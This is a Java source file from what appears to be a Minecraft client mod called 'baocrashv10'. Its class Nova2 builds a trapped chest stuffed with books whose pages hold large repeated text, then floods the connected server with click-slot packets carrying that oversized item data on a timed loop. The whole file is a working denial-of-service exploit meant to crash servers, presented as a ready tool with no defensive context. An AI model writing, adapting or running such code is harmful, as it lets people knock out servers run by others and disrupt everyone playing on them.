package com.baosmp.baocrashv10.modules;
import it.unimi.dsi.fastutil.ints.Int2ObjectMaps;
import net.minecraft.item.ItemStack; import net.minecraft.item.Items;
import net.minecraft.nbt.NbtCompound; import net.minecraft.nbt.NbtList; import net.minecraft.nbt.NbtString;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.screen.slot.SlotActionType;
import net.minecraft.component.DataComponentTypes; import net.minecraft.component.type.NbtComponent;
import com.baosmp.baocrashv10.helpers.PacketHelper;
import java.util.concurrent.*; import java.util.concurrent.atomic.AtomicInteger;
public class Nova2 {
    private static ScheduledExecutorService ex;
    public static void send(int packets, int size, int amount, int scales, String type, int sleep, long loops) {
        if (ex != null && !ex.isShutdown()) ex.shutdownNow();
        NbtCompound bookTag = new NbtCompound(); NbtList pagesTag = new NbtList();
        String pageText = "A".repeat(Math.min(size, 1024));
        for (int i = 0; i < amount; i++) pagesTag.add(NbtString.of(pageText));
        bookTag.put("pages", pagesTag); bookTag.putString("author", "madeq"); bookTag.putString("title", "sigma");
        NbtList chestItemsTag = new NbtList();
        for (int i = 0; i <= scales; i++) {
            NbtCompound itemTag = new NbtCompound();
            itemTag.putByte("Slot", (byte) i); itemTag.putString("id", type.equalsIgnoreCase("default") ? "minecraft:writable_book" : "minecraft:written_book");
            itemTag.putByte("Count", (byte) 1); itemTag.put("tag", bookTag); chestItemsTag.add(itemTag);
        }
        NbtCompound blockEntityTag = new NbtCompound(); blockEntityTag.put("Items", chestItemsTag);
        NbtCompound chestTag = new NbtCompound(); chestTag.put("BlockEntityTag", blockEntityTag);
        ItemStack stack = new ItemStack(Items.TRAPPED_CHEST);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(chestTag));
        AtomicInteger check = new AtomicInteger(0);
        ex = Executors.newSingleThreadScheduledExecutor();
        ex.scheduleWithFixedDelay(() -> {
            if (check.get() >= loops || !PacketHelper.isConnected()) { ex.shutdown(); return; }
            for (int i = 0; i < packets; i++) PacketHelper.send(new ClickSlotC2SPacket(0, 0, 20, 0, SlotActionType.QUICK_MOVE, stack, Int2ObjectMaps.emptyMap()));
            check.getAndIncrement();
        }, 0, sleep, TimeUnit.MILLISECONDS);
    }
}